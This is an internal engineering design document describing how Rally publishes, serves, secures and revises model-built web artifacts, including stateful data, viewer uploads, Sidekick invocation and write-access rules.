# Reactive web artifacts

## Canvas artifact access

Published websites and files now inherit the Canvas’s artifact audience. The serving host authorizes each request from a local versioned snapshot; public access is explicit. This replaces the earlier public-by-default fallback and session-as-permission model. Routing remains unchanged. See [Canvas artifact access](canvas-artifact-access.md).

A **reactive artifact** is a directory a Canvas's Chat or a Sidekick run published that Rally also
*serves publicly*, at a stable per-artifact HTTPS origin. A landing page, a
dashboard, a calculator, a poll: the model
writes ordinary files in the Terminal sandbox exactly as it writes a document,
publishes the directory with the same tool, and what lands in the rail is a page
people open rather than a code listing.

Read this before changing anything that publishes a directory, serves an artifact
origin, or touches the facet that holds a stateful artifact's data. The
reasoning behind the design is in
[the PRD](PRDs/2026-08-29_live-web-artifacts/prd.md); this document is what
exists.

## Where the code lives

| Path | Responsibility |
| --- | --- |
| `packages/contracts/src/artifacts.ts` | The shapes both sides agree on: the manifest schema, the site MIME type, the hostname derivation, the asset and isolate keys, the viewer header names. Parsed on both sides rather than trusted across. |
| `apps/api/src/services/terminal/site-publish.ts` | What a published directory *becomes* — the entry-file rule, the stateful-class check, the content-type table, the zip bundler, and the one asymmetric kind transition. |
| `apps/api/src/services/terminal/site-import.ts` | Reading a version's files back out of the bucket, and the whole-tree replacement that writes them — never a merge. |
| `apps/api/src/services/terminal/site-resource-bridge.ts` | Writing one version: assets and manifest into the bucket, the registry row, the supervisor's pointer. The order is the contract. |
| `apps/api/src/services/artifact-hostname.ts` | Reserving a random eight-character hostname in shared platform D1 with permanent collision tombstones. |
| `packages/db/platform-migrations/` | The content-free, platform-shared D1 schema used by both product regions and both artifact Workers. |
| `apps/api/src/services/terminal/runtime.ts` | `inspectPublishTarget` (what a path is) and `publishDirectory` (reading the tree and dispatching). |
| `apps/api/src/durable-objects/artifact-host-do.ts` | One supervisor object per artifact: version pointer, viewer sessions, error log, and the facet that runs the model's storage class. |
| `apps/api/src/artifacts/index.ts` | The artifact serving Worker's entry point — a second Worker, its own origin, its own bindings. |
| `apps/api/src/artifacts/serving-policy.ts` | The three fences: the page CSP, the fetch-metadata admission, and the prior-version mount rules. |
| `apps/api/src/artifacts/annotation-script.ts` | Which responses carry Rally's annotation script (a viewer session, or the browser client's frame), the served file at `/__rally/picker-<hash>.js`, and its head-first injection. |
| `apps/api/src/artifacts/read-only-sql.ts` | What a data query may run (`admitReadOnlyStatement`) and what a row write may run (`admitDataWriteStatement`), how a dynamic table name is admitted, and which tables are private to a viewer (`viewerTables`, `artifactRowScope`). |
| `apps/api/src/artifacts/hostname-routes.ts` | The stub-to-artifact lookup, shared by the serving Worker and the API. |
| `apps/api/src/services/artifact-site-resolution.ts` | The hostname-to-organization lookup behind `/browser/sites/resolve`, for signing in from a site's link. |
| `apps/api/src/artifacts/facet-host.ts` | The Rally-authored module source loaded into a stateful artifact's facet beside the model's own. |
| `apps/api/src/artifacts/asset-loopback.ts` | `ArtifactAssetLoopback`: the `ASSETS` binding, as an exported entrypoint. The file-reading capability that crosses into an artifact's isolate. |
| `apps/api/src/artifacts/stored-object-response.ts` | `storedObjectResponse`: every stored byte Rally serves (a published file, a static asset, an `ASSETS` read), with one byte range honoured. |
| `apps/api/src/artifacts/sidekick-dispatch.ts`, `sidekick-forwarder.ts`, `sidekick-input.ts` | App-scoped Sidekick invocation: the facet loopback, the serving Worker's narrow API service bridge, and the common input parser. |
| `apps/api/src/durable-objects/artifact-sidekick-bindings.ts` | Resolving accepted named bindings and checking the attached, open Canvas. |
| `apps/api/src/artifacts/asset-shim.ts` | The two module sources that run inside the isolate: the wrapper that makes `fetch(string)` true, and the entry Rally puts in front of a stateless active site's own module. |
| `apps/api/src/artifacts/pages.ts` | The neutral page, the plain error page, the fragment-to-cookie bootstrap with its Safari storage access steps, and Safari's one-time access page. |
| `apps/api/src/artifacts/uploaded-files.ts` | Viewer uploads as a site serves them: the headers every upload is sent with (the inline allowlist and the CSP `sandbox`), and `ArtifactFilesLoopback`, the `FILES` binding a stateful site's isolate holds. |
| `apps/api/src/durable-objects/workspace-resources-storage.ts` | The upload's Workspace row: create as draft, keep, delete unless held, and which ids a `send({ files })` may name. |
| `apps/desktop/src/renderer/lib/artifact-access-window.ts` | The app's half of Safari's storage access step: opening the fixed access page for its own frame, and reloading the frame from a fresh address after. |
| `apps/api/src/services/workstream-artifact-data-tools.ts` | The data tools' contract, three reads and `write_artifact_data`: what a model sees, and which sites are unreachable. No `Env` — its wiring is next door. |
| `apps/api/src/services/workstream-artifact-data-wiring.ts` | Resolving a reference through the standard visibility loader, reaching the supervisor through the one supported resolver, and the write gate: which runs are offered the write tool (`artifactDataWriteAccess`) and which sites each may write (`resolveWritableArtifact`). |
| `apps/api/src/durable-objects/workspace-artifact-data-write.ts` | WorkspaceDO's one read for the write gate (`artifactDataWriteFacts`): the artifact a resource is, its Canvas, whether that Canvas is archived, and whether it is attached to the Sidekick named. |
| `packages/prompts/harness/document-generation.ts` | The standing policy's `# Sites` section: the trigger and the manners, and nothing else. |
| `packages/skills/platform-skills/building-live-sites-skill.ts` | The loadable skill that carries the build craft, scoped to the Terminal plugin. |
| `packages/skills/task-skills/publishing-a-feed/skill.ts` | The loadable skill for any feed an app subscribes to without signing in, with its page and copyable link, composing the build craft above. |
| `apps/api/src/services/artifact-open-service.ts` | The identity-bearing door into an artifact origin: the open-time visibility check and the fragment-carrying URL it mints. Public reads bypass it and remain anonymous. |
| `apps/desktop/src/renderer/components/site-resource-detail.tsx` | The site detail: the pane it measures and hands over, the actions and lazy menu levels it contributes to its host, and the Stored data pop-out. |
| `apps/desktop/src/renderer/components/detail-header-actions.tsx` | How a detail hands its actions to the header of the rail or panel showing it, as data the host draws as its own. Not artifact-specific: it is what keeps this detail's controls out of the page it is showing. |
| `apps/desktop/src/main/artifact-viewers.ts` | What the desktop will load into an artifact surface, the preview rectangle's clamp and corner, the shared isolation contract, the activation gate on leaving the origin, and the overlay rule. |

### Publishing

A site has three publishers, and one function holds the order they share.
`publishSiteVersion` (`services/terminal/site-resource-bridge.ts`) claims the
version, writes its files and manifest, reserves the hostname, calls the
publisher's own `recordResource` to insert or swap the resource row, then
registers the artifact and points the host at it (`activateSiteVersion`). A
publisher supplies only what is its own:

- **Rally's publish** (`terminal/resource-bridge.ts`): the files a run wrote
  in the sandbox, the run as author, and a lost race as
  `resource_publish_conflict`.
- **A person's publish** (`canvas-publication-service.ts`), from Claude,
  ChatGPT or OpenCode through `POST /canvases/:id/artifacts`: the person as
  author, never an active site, and a lost race settled by whether the winner
  published the same content ([`rally-mcp.md`](rally-mcp.md#publishing)).
- **A Canvas seed's publish** (`canvas-seed-service.ts`): Rally's own files
  with no sandbox, `system` as author, and only ever version 1
  ([`canvas-seeds.md`](canvas-seeds.md)).

`activateSiteVersion` on its own is the repair for a publish that stopped
between the row and the pointer: an unchanged retry and a resumed seed both
call it with the manifest the row holds. The row writes themselves live in
`services/resource-publication.ts`.

`publish_resource` accepts a directory. It gains no parameter for what
to do with one: **the kind is resolved from the directory's root entry**, because
a parameter restating what the files already say is a parameter that can disagree
with them, and the disagreement would be invisible until serve time.

```
root index.js   → active site   (Rally executes it per request)
root index.html → static site   (assets only)
neither         → archive       (one downloadable zip)
```

`index.js` wins over `index.html`, because an active site almost always ships
both — the module routes its own paths and falls through to the page — so the
module's presence is the stronger signal rather than a tie.

The path's shape is asked once, in one command that also enumerates the tree
with each file's digest (from the sandbox's digest cache where the file has not
changed; [terminal workspaces](terminal-workspaces.md)). A file the live version
already holds is stored, a page, the server module or the preview image is read
and checked against its digest, and every other file streams into storage, where
R2 checks it. A file rewritten in between is a producer that has not finished,
and publishing half of one version with half of another would be a site that
renders inconsistently with nothing to point at.

An **archive** rides the ordinary document publish path unchanged: it is one
file's bytes with a zip's mime type, so identity, replay, version capture, and
the rail entry behave exactly as a document's do. A **site** takes its own path,
because almost nothing is shared — its stored content is a manifest rather than
the thing a viewer sees, its bytes go to blobs keyed by their digest, and it has a
supervisor object to point at afterwards.

Every new site version also gets a normalized social preview. Publish reads the
root page's Open Graph, Twitter/X, title, description, and local preview-image
references. An authored local PNG, JPEG, GIF, or WebP is kept with its measured
dimensions. When the page omits usable artwork, Rally writes a deterministic
1200×630 PNG under `.rally/` using the page title and stores its descriptor in
the manifest. This is publish-time work: a crawler request never parses source
metadata, probes an image, or generates a card. `.rally/` is a platform-reserved
directory and authored files there are refused before any version is written.
The bitmap font transliterates accented Latin text and gives titles with no
supported glyphs a stable visible site code; an authored card remains the right
answer for non-Latin branding.

**Looking before announcing.** The model writes a site's markup without
seeing it, so the skill has it serve the directory in the sandbox, screenshot
it with Playwright at 400px and 1280px, and look with `view_image` before it
announces the site. A public active site is screenshotted at its published
URL, since `index.js` does not run under the local server; a protected one
answers the sandbox with its 401 page, so it gets the local layout check only.
Where Playwright is missing the model publishes and says it could not check
the layout. [`terminal-workspaces.md`](terminal-workspaces.md) owns the image
and the tool.

Assets within a version upload through at most six whole-upload workers. That is
a conservative per-invocation budget based on Cloudflare's six connections
waiting for response headers; it is neither a hard transfer cap nor an
account-wide limit. Every writer settles before publication can continue; any
failed asset prevents the manifest write. This preserves the assets-before-manifest
barrier without adding each independent R2 round trip to the publication latency.

### Sites built from structured data

The site skill loads `using-external-structured-data` for initial builds and
refreshes. That shared skill owns source reads, transfer, transformation and
field validation; see [its procedure](../packages/skills/task-skills/using-external-structured-data/skill.ts).
The site skill retains the destination's data format, recovery and publication.

A site built from records in connected accounts is stateful by default, not a
snapshot file: the records are rows, the page polls for them, and the agent
offers a Sidekick whose runs upsert new records with `write_artifact_data`.
Source-filled columns and the columns people edit are kept apart, so a refresh
never overwrites an edit. A snapshot is for data fixed at one time.

### Revising

The `building-live-sites` skill directs both interactive agents and Sidekicks
refreshing a site to load Terminal for file editing, import and publication.
Loading the skill supplies instructions without activating those tools. Each
refresh imports the published source because local files may be stale. The
skill points background agents back to their ordinary [result handoff](agent-communication.md#boundary). Preserving
identity requires both the original publication conversation and directory path.
A Sidekick run publishes into the Canvas it was asked to update, or creates a
new Canvas with the Sidekick as its writer; a Canvas's Chat publishes into its
own Canvas ([`canvases.md`](canvases.md)). Importing the source does not change
that target. The protected door admits a Canvas's site to the Canvas's audience
(`canvasAdmits`), and the site surfaces (the rail's site detail, the preview
pane, the Data view, the artifact window) are on for every signed-in window
with no flag: `live-artifacts-enabled` is retired and must not be revived as a
rollout control, since it would now be a kill switch for Canvases.

A run asked to change a site it did not build — or built in a session that has
since ended — brings the files back first, through `import_resource`
on the site's own resource id. The manifest is the index, and `index.js` is
materialized alongside the assets even though a viewer's request for it 404s:
"module, not asset" is a rule about the *serving* path, and a model that could
not see its own server could not revise it. Each path is checked with a
metadata read first, so a version missing a file is refused before anything is
planned, then read and written to the sandbox one file at a time, so a site
holding many large files is never in Worker memory at once. The version
imported is the one the resource points at, so an edit starts from what viewers are being served rather
than from whatever an earlier sandbox happened to hold.

**A site import names its destination.** The deterministic placement that gives
a file import its provenance — a fixed path, a digest, a reuse when they match —
has nothing to match against for a tree, and the path a site wants is not
Rally's to pick: it is the one the site publishes from, because republishing
exactly that path is what updates this site instead of minting a second one at a
second URL. An import that omits `destinationPath` is therefore refused with
that path, `.rally-output/<source path>`, spelled from the workspace root the
import measures from rather than the output directory publication measures
from.

`overwrite` is **whole-tree replacement, never a merge**. Merging would leave
behind files a later version deleted, and the next publish would ship them back
as though somebody had restored them on purpose. The tree is staged beside the
destination, the existing directory is renamed aside rather than deleted, and
the staged tree is moved into place — so an install that fails puts the previous
tree back, and only an install that succeeded removes it. A refusal costs
nothing: the destination is inspected while the staging directory is created,
before any durable import row exists and before a byte moves, because a
`planned` row that outlives a refused call reads to the next acquisition as a
revoked import and replaces the whole sandbox.

The one manifest asset source import deliberately omits is a preview marked
`generated: true`. It is Rally's derived output, not model-authored source;
returning it to the sandbox would make an unchanged import-and-republish look
like a source edit and could duplicate the generated asset. Authored preview
images carry `generated: false` and import normally.

### Calling dedicated Sidekicks

An active app may bind many Sidekicks under distinct JavaScript identifier
names. A Sidekick has at most one `invocation` trigger, naming one stable
`artifactId` and one `bindingName`. The accepted Sidekick definition owns the
binding; there is no manifest copy or second binding registry. Saving acceptance
checks that the artifact is active and its open Canvas is attached to the
Sidekick, and atomically refuses another non-archived Sidekick's use of the
same name on that app. A paused Sidekick retains its binding name.

`publish_resource` returns the canonical `artifactId` alongside `resourceId`
on its site result, including an unchanged republish. Canvas authoring gives
the wizard that artifact ID to save the invocation trigger; the resource ID
remains the address used by the artifact data tools.

Generated server code submits tasks through
`env.SIDEKICKS.shoppingOrganizer.send({ operationId, input: { item: "Greek yogurt" } })`;
a `SiteData` handler uses `this.env.SIDEKICKS`. The host supplies the app's
workspace, artifact ID and published version. Generated code chooses only the
binding name and task data. The call resolves with `{ runId, reused }` after
durable admission, so the route can return HTTP 202. It does not await inference
or artifact writes. `operationId` identifies one submission across retries;
reusing it on the same Sidekick and artifact returns the original run and input. Both
serialized opening fields must fit the existing `MESSAGE_MAX_CHARACTERS`
transcript limit before a run is committed; oversized payloads fail with
`sidekick_invocation_input_too_large`. App code receives refusal codes in
`Error.message`, including across both runtime paths.

Organization-wide Sidekick and Canvas lists keep the released `triggerKinds`
vocabulary. Invocation is advertised through optional `hasInvocationTrigger`
metadata; matching clients use it for the app-request label. Older clients can
still read the lists while invocation-specific definition/history screens need
a matching client.

Stateless sites receive an exported `ArtifactSidekickForwarder` capability in
the serving Worker. It calls the regional API's `ArtifactSidekickDispatcher`
through the typed `ARTIFACT_SIDEKICKS` service binding. Stateful facets receive
the API Worker's own scoped loopback, which reaches WorkspaceDO directly.
Neither path calls the artifact supervisor while its facet is serving the
submission, avoiding a request waiting on itself. Both retain
`globalOutbound: null`, and no product credentials enter generated code.

WorkspaceDO resolves the live accepted binding and admits an ordinary independent
Sidekick run, with the input and app resource ID in its opening. The model
projection admits that opening as labelled, untrusted user-role task data when
it is the run's trigger; the transcript system row alone is not model history. Paused or
archived Sidekicks, removed bindings, and detached or archived Canvases refuse
new admission. The serving version is recorded as provenance; a republish does
not invalidate the stable app binding. Runs retain the existing Sidekick principal,
delegation, tools, account access and write rules. Invocation is permission to
start that work; it does not reduce execution authority to this artifact or
introduce viewer-specific execution. Sidekicks use standard data tools such as
`write_artifact_data`, and the app sees committed writes on its next data read.
No additional write-deduplication protocol is introduced.

The Canvas's site-building skill describes publishing the app first, creating
its dedicated Sidekicks with the returned artifact and resource IDs, configuring
their named invocation triggers, and reusing them across app revisions. A run
ID does not grant public transcript access. Apps can keep operation status in
their own data when their experience needs it; Sidekick run history and task
outcomes retain their normal access rules.

### Viewer uploads

A stateful site takes a file from a viewer by defining an `onUpload` method on
its `SiteData`. Publish derives the opt-in from the code, as it derives
`stateful`: `declaresUploadHook` matches a method definition (`onUpload(` or
`async onUpload(` at the start of a line), not a call or a comment, and the
manifest records `uploads: true`. A stateless or static site cannot opt in,
because it has nowhere to remember what it kept. See the
[artifact file store PRD](PRDs/2026-12-02_artifact-file-store/prd.md).

A page posts `fetch("/__rally/files", { method: "POST", body: formData })` with
one `file` part, any text fields, and optionally an `uploadId` the page mints.
The serving Worker admits it like any request, refuses a cross-origin `POST`
with 403 (as `/__rally/redeem` does; elsewhere such a request reaches the
handler anonymous), and hands the request, viewer headers set and cookie
stripped, to `ArtifactHostDO.acceptUpload`. Everything after that runs in the
supervisor, in the API Worker, because the Workspace row, the staged-object
ledger and the facet are reachable there and none is from the serving Worker:

1. No `uploads: true` in the live manifest answers 404
   `artifact_uploads_not_enabled`. A `Content-Length` over
   `MAX_ATTACHMENT_BYTES` answers 413 before the body is read, and a body
   with no length (chunked) is read through `readBoundedRequestBytes`, which
   stops at the limit, before it is parsed. The whole body is measured, so a
   file within a few kilobytes of the limit can answer 413 for its multipart
   framing.
2. The type is checked with `sniffMediaContainerMime` (MP4, M4A, WebM, which
   the shared check leaves generic for chat) and then
   `verifyAttachmentMimeType`, the bytes are staged
   with `putStagedResourceObject`, and `WorkspaceDO.createArtifactUpload`
   commits a `draft` `resources` row: `provider = 'avalon_upload'`,
   `resource_type = 'artifact_upload'`, no uploader, `metadata.artifactId`.
   It is linked to no Canvas, so no member reads it by id.
3. The facet host's `rallyUpload` calls the site's `onUpload(file, { fields,
   request, uploadId })` once, with a body-less copy of the request. The
   supervisor parses the return with `ArtifactUploadDecisionSchema`. The file
   has no index entry yet, so `FILES.get(file.id)` from inside the hook
   answers 409, not a 404 that would read as "no such file"; the ids whose
   hook is running are held in memory, as `uploadId`s in flight are below.
4. On `keep: true` the host's `uploaded_files` index gets the entry and then
   the row becomes `attached` (`keepArtifactUpload`); 201 answers
   `{ file, reply }`, after checking the reply can be sent as JSON (500
   `artifact_upload_reply_invalid` otherwise, before anything is kept). A
   decline answers the hook's 401 or 403 with
   `artifact_upload_declined`; a throw answers 500
   `artifact_upload_hook_failed` and records the reason in the error ring for
   an identified uploader only; an invalid decision answers 500
   `artifact_upload_decision_invalid:<field>`. Each of those deletes the row,
   and the deletion triggers queue its bytes, unless the hook already sent
   the file to a run, which then holds it. A crash before the decision
   leaves a draft the 24-hour reaper removes.

An `uploadId` makes a retry of a kept upload return its first 201 without
calling the hook again: the answer is stored on the file's own
`uploaded_files` row (`upload_id`, `answer_json`), so it lives exactly as long
as the file and needs no pruning. A decline or a failure is not recorded, so a
retry asks the hook again (a viewer who signs in after a 401 gets a fresh
answer). The hook receives the `uploadId` too, and the skill teaches it as the
`operationId` of any `send`, so a retry that does reach the hook again starts
no second run. A retry while the first attempt runs answers 409
`artifact_upload_in_progress`. In-flight attempts are held in memory, not in a
row, so an eviction mid-upload leaves nothing that would refuse the retry.

A file the hook kept with `served: true` answers at
`/__rally/files/<id>/<name>` to anyone the site's audience admits. The lookup
rides the admission call (`admitRequest({ uploadedFile })`), so serving an
upload makes no second hop and no WorkspaceDO call. It is sent like other
stored bytes (`storedObjectResponse`, `private, no-cache` revalidation,
ranges), with its own type and `inline` only for an exact allowlist (PNG, JPEG,
GIF, WebP, PDF, MP3, M4A, MP4, WebM, plain text). Every other type, SVG and
every `+xml` included, is sent as `application/octet-stream` and `attachment`,
so no browser renders it and no HTML rewriting downstream mistakes it for a
page. Every upload but a PDF also carries the CSP `sandbox` directive, set by
`uploadedFileHeaders` and kept by `withSecurityHeaders` when it applies the
artifact policy, so a site's own `FILES.get` answer has it too, and by
`allowBrowserFraming`; a PDF does not, because Chromium's viewer refuses
a sandboxed document. An unserved, deleted or unknown id answers 404. This
route is the one place Rally serves site content around the site's handler,
by the handler's own decision at upload time.

A stateful site's code reaches its own uploads through `this.env.FILES`:
`get(id, request)` answers the file, served or not, with the same headers and
`Range` handling; `delete(id)` removes it. The binding is
`ArtifactFilesLoopback`, an API Worker entrypoint scoped by props to one
artifact, and both calls read that artifact's host index, so another artifact's
id is not found. Delete removes the Workspace row and bytes first, unless a
conversation links them (`held`, in which case they stay as long as that
conversation does), and the index entry after, so a failed call leaves the file
listed and the delete can be retried. `purge` deletes each upload the same way
before clearing the index and attempts.

The index and the Workspace row live in different objects, so no write covers
both. Each path orders its two writes so a crash between them leaves something
a person can see: a kept upload writes its index entry before it commits the
Workspace draft (an entry whose draft the reaper later takes is listed and
answers 503 until deleted), and a delete goes the other way. A Workspace row no
index names would be a file no list shows and no path removes.

### Serving

The artifact serving Worker is a second entrypoint in `apps/api`, deployed as its
own Worker on its own origin. A public address is
`<stub><region>.rallyusercontent.com` for a new stub: random lowercase
letters and digits followed directly by the region's one-character suffix,
`k3x9q2mzg`. An older four-word stub keeps its hyphenated form,
`<stub>-<region>`. The Worker reads exactly one
indexed row from the content-free `rally-platform` D1 database to recover the
artifact UUID, then reaches the existing UUID-addressed supervisor. Legacy UUID
hosts keep parsing so an old bookmark remains valid; every newly minted or lazily
migrated URL uses a stub.

Fences apply in this order, all before any model-authored code runs:

1. **Host** — not an artifact host, or the wrong region's, answers the neutral
   page.
2. **Fetch metadata** — decides only whether a request may carry identity:
   same-origin requests and genuine top-level navigations may; everything
   else, any method from any origin, proceeds anonymously. See
   [Invariants](#invariants).
3. **Local admission** — `ArtifactHostDO.admitRequest` checks its locally
   projected Canvas artifact policy and optional identity session. A valid
   session supplies identity; the latest local policy supplies permission.
   Anonymous requests need explicit public access. There is no cross-DO or
   product D1 permission lookup while serving.

Then `/__rally/*` paths are Rally's own (the access bootstrap, the redeem
endpoint, prior-version mounts, and a site's uploads under `/__rally/files`;
see [Viewer uploads](#viewer-uploads)) and everything else is artifact content: assets
resolved against the manifest for a static site, the loader for a stateless
active one, or the facet for a stateful one.

Stored bytes (a published file, a static asset, and an asset a site's code
reads through `env.ASSETS`) are served by `storedObjectResponse`, after
admission. Each response carries `Accept-Ranges: bytes`, its `Content-Length`
and the object's `ETag`. A `GET` with one range (`bytes=a-b`, `bytes=a-`,
`bytes=-n`) gets `206` with `Content-Range`; a range past the end gets `416`;
a request for several ranges, or an `If-Range` naming another version, gets
the whole object with `200`. A `HEAD` reads only the object's metadata. An
`If-None-Match` naming the current `ETag` (weakly, in a list, or `*`) gets
`304`; one that does not match leaves a `Range` beside it honoured. A
published file or a static site's asset other than a page is `private,
no-cache`, so the browser keeps it and asks again, admitted, on each use. A
page, a file opened by a document navigation (whose back-forward copy a browser
shows without asking), and anything an active site's code returns stay
`private, no-store`. A published
file is served at `/`, `/index.html`, and any plain file name (`/<name>.<ext>`),
so its link keeps working after a rename. HTML
that Rally rewrites (the social tags, the annotation script, a prior
version's base) is a new body each time and is always sent whole: a static
site's rewritten page is built fresh, an `env.ASSETS` read of HTML ignores
`Range` because the serving Worker may inject into an active site's response
afterwards (and is never answered `304`, for the same reason), and an injected response loses its `Content-Length`, `ETag`,
`Accept-Ranges` and `Content-Range`, which `HTMLRewriter` would otherwise keep
from the stored page.

For successful current-version HTML, the Worker adds the manifest's normalized
canonical, description, Open Graph, and Twitter/X tags after authored tags, so
the page's own values win and Rally fills what is missing. Static injection is
limited to the root `index.html`; a second page keeps its own metadata rather
than receiving the home page's title. Static HTML is already bounded by the
publish ceiling and is rewritten as text; an active handler may stream, so its
response is transformed with `HTMLRewriter` instead of buffered. The preview
URL points at the site's ordinary asset path with an artifact-version query.
That path choice is security-significant: a protected active handler's early
viewer guard still covers the preview image, while a new version gets a
different crawler cache key without adding a Rally route that could bypass
model-authored access control. It also means every active handler must keep the
taught `env.ASSETS.fetch(request)` fallback for the generated image to resolve;
Rally deliberately does not route around a handler that owns access control,
except for an upload the handler itself chose to serve (see
[Viewer uploads](#viewer-uploads)).
Error pages, redirects, JSON, historical versions, and manifests from before
this field existed are not rewritten.

### Access

The lite browser uses the existing browser platform adapter to open an authorized
site in another tab. It does not require the Electron-only native preview bridge.
Artifact open, error, and data API routes accept both member and guest workspace
relationships; `ArtifactOpenService` applies the same resource authorization to
both. A guest receives viewer identity only for a resource exposed in their
shared scope. This does not change public content serving below.

API read admission and its revocation contract are owned by
[authorization](authorization.md).

The agent data tools resolve a supplied resource ID or alias through the shared
resource point lookup, rather than searching a page of attached sites. A
Sidekick can query a site its execution user can read without attaching it;
discovery remains limited to its related conversations.

Published content inherits the owning Canvas's artifact audience. A static or
active site's pages, assets and submissions are admitted by Rally before any
model-authored code runs. Anonymous visitors are admitted only when the local
snapshot explicitly permits public access. Static sites can therefore be private.
Generated code can further restrict actions or individual rows; it cannot bypass
Rally's gate. The site skills teach it not to by default: whoever the audience
admits may use every feature, signed in or not, and only an action that needs to
know who is acting (one vote per person, a person's own rows, requested
attribution) checks the viewer header. The agent sets the audience itself with
`set_artifact_audience`, owned by [Canvas artifact access](canvas-artifact-access.md). Public does not mean indexed: the existing `noindex` header remains.

`ArtifactHostDO.admitRequest` checks its own SQLite snapshot and session records
on every request. A missing snapshot or an unavailable host fails closed; it
never becomes an anonymous public fallback. Queue propagation, file hosting and
migration defaults are owned by [Canvas artifact access](canvas-artifact-access.md).

**Signing in from the site itself.** Someone who follows a site's link
directly has no viewer session. `/__rally/sign-in?return=<path>` sends them to
the browser client's site-opening page
(`artifactSiteOpenPath`, owned by [`browser-client.md`](browser-client.md#shared-site-resources)),
which signs them in, opens the site's organization and mints an access code
as below, with the return path riding the bootstrap's query. The redeem
endpoint reduces that value with `artifactReturnPath` to a path on this site
outside `/__rally`, so a crafted link cannot turn an artifact host into an open
redirect. The route is answered before the hostname lookup, so it is the same
for every host. And so that a protected site needs no sign-in code of its own,
the serving Worker turns its handler's **401** into that redirect when the
request is a page load (`GET`, `Sec-Fetch-Mode: navigate`,
`Sec-Fetch-Dest: document`) with no viewer session. A script's fetch, a
crawler and an unfurler still get the handler's 401. The handler decided the
refusal; only its page is replaced. Prior versions, which already require a
session, redirect the same way.

`POST /resources/:id/artifact/open` mints a single-use code against current
canonical resource access — current membership plus an accessible conversation
attachment, including a child-only grant. Legacy parent visibility is insufficient. A resource that does not exist and one the
caller cannot see produce the same 404, so the endpoint is not an existence
oracle. **The code never travels in a request URL.** The desktop lands on
`/__rally/open#<code>`, where a Rally-served bootstrap page reads
`location.hash` — which a browser never sends to a server — clears it from the
address bar, and `POST`s the code in a request body. The redeem endpoint never
serves artifact content: it consumes the code, sets the cookie, and redirects, so
no artifact document is ever loaded at a location that held the code. The
bootstrap is served before the hostname route is read, since it is the same
page for every host. This
Rally-authored bootstrap is the only response with
`Referrer-Policy: same-origin`, which keeps Chromium's Origin non-opaque on the
redeem POST; the artifact document reached after redemption returns to
`no-referrer`.

The lazy move from a legacy UUID host to a readable host is an origin change.
Server-side facet data is unaffected, but browser-owned cookies, local storage,
and IndexedDB under the legacy origin are not copied to the readable origin and
become unreachable from later opens. Artifacts currently use Rally's server-side
data surface for durable state, so preserving that browser-local state was not
worth retaining UUID origins for newly opened sessions.

Data-table inspection returns every row to the site's author and to Sidekicks,
and only their own rows in per-viewer tables to anyone else; see
[Per-viewer rows](#per-viewer-rows).

Data-table and error-log inspection use the same registry and canonical resource
admission as navigation, but do not load a viewer profile or mint a
browser bootstrap code. Only actual navigation calls `openForViewer`. Inspection
also does not migrate legacy hostnames: it addresses the artifact object by ID.

### Stateful artifacts

A site whose `index.js` exports `class SiteData extends DurableObject` gets its
own isolated SQLite database, run as a **Durable Object facet** of its supervisor.
Rally assembles the dynamic worker's `modules` map, so the facet never loads the
model's class directly: a Rally-authored module imports `SiteData` and runs a host
class that **instantiates it and holds it as a field**, passing the same `ctx`.
Both objects address one database while living on separate prototype chains, so
the host answers RPCs the model's code never defined — describe, query, page,
and one write — over the same rows the page reads and writes.

#### Writing rows from a run

The site's own code writes its database from viewer traffic
(`fetchThroughFacet`), and always has; nothing here changes that. Beside it,
`write_artifact_data` lets a run change rows without republishing the site: a
recurring Sidekick run inserts a row per new email, and the page shows it on
its next read. The tool takes `{ resource, sql, params? }` like
`query_artifact_data` and reaches `ArtifactHostDO.writeData`, which forwards to
the facet host's `rallyWrite`. Its `params` are strings and numbers only: the schema a provider is sent cannot carry a null beside two scalar types, so a statement that stores no value spells `NULL` itself. A Canvas's Chat writes only a site its own Canvas holds (`artifact_in_another_canvas` otherwise): a site of another Canvas attached to the conversation as context is readable there and not that Chat's to change.

- **One data statement.** `admitDataWriteStatement` admits exactly one
  statement opening with INSERT, UPDATE, DELETE or REPLACE (or a `WITH` whose
  body does), over the scanner the read admission uses. Everything else is
  refused: a SELECT is pointed at `query_artifact_data`, and CREATE, ALTER,
  DROP, PRAGMA, ATTACH, VACUUM and transaction control are simply not on the
  list. The site's own code owns its schema; a run changes it by revising
  and publishing the site.
- **Applied whole or not at all, with no version.** `rallyWrite` runs the
  statement in one transaction and commits it. No artifact version is made,
  the facet is not restarted, and nobody is notified.
- **What comes back.** `{ rowsWritten }`, plus the rows of a `RETURNING`
  clause, at most 200 with `truncated`. `rowsWritten` is the engine's
  physical counter, which counts index entries
  ([Mutation outcomes](durable-object-sqlite.md#mutation-outcomes-use-returned-witnesses)),
  so the tool description tells the model to use `RETURNING` to learn which
  rows changed. A refusal by the site's database (a missing table, a
  constraint) is returned as `sql_error` in SQLite's own words, which name
  only the site's schema; nothing was written.
- **Not repeated blindly.** The tool is `mode: "write"`,
  `idempotency: "record_before_execute"`: the site's database dedupes on no
  key Rally supplies, so an interrupted call is never run again by the host.
  The description asks for an idempotent statement (`ON CONFLICT DO NOTHING`
  on a unique key). No person confirms a call.

**Who may write** is decided by the host from the loop input, never from a
model argument (`artifactDataWriteAccess`). A run that is not on this list is
not offered the tool:

1. **A Canvas's Chat** (parent kind `canvas`, conversation `"0"`, a person's
   principal) may write a site linked to that Canvas: the resolution its
   reads use, not widened.
2. **A Sidekick run** (`automationRun` present) may write a site only when the
   site's Canvas (`artifact_registry.workstream_id`) is attached to that
   Sidekick: a `sidekick_conversation_attachments` row for the Sidekick with
   `parent_kind = 'canvas'`, the Canvas's id and `substream_id = '0'`, and a
   `canvas_directory` row that is not archived. That table is the only
   Sidekick-to-Canvas edge the gate reads. The run must also be able to read
   the site, as for a read; being able to read it is not enough to write it,
   and the refusal is `artifact_canvas_not_attached`. A run a schedule or
   an event started writes as the Sidekick itself: the attachment is the
   Sidekick's own reach and is all it needs. A run a person asked for (the
   Run button or a message, as a delegate or under their own access) also
   needs that person to be able to open the Canvas now, and so does a call
   that names a run id with no run row
   ([`automation-lifecycle.md`](automation-lifecycle.md#who-a-run-acts-as)).
3. **A Sidekick's wizard** (its conversation `"0"`, a person's principal) may
   write under the Sidekick run's rule, attachment included, and only as a
   person who can open the site's Canvas now. It is there to check a row write
   it saves before the first real run makes one; its guide says to use a row it
   can tell is a test and delete it after.
4. **A background agent** writes as its root does: a Chat's agent under rule
   1, a wizard's under rule 3, and a run's worker under rule 2 with its run's
   id ([`agent-loop-types.md`](agent-loop-types.md#a-background-agent-acts-with-its-roots-authority)).
5. **Nobody else**: not a Chat under Organization authority, or any other
   parent kind.
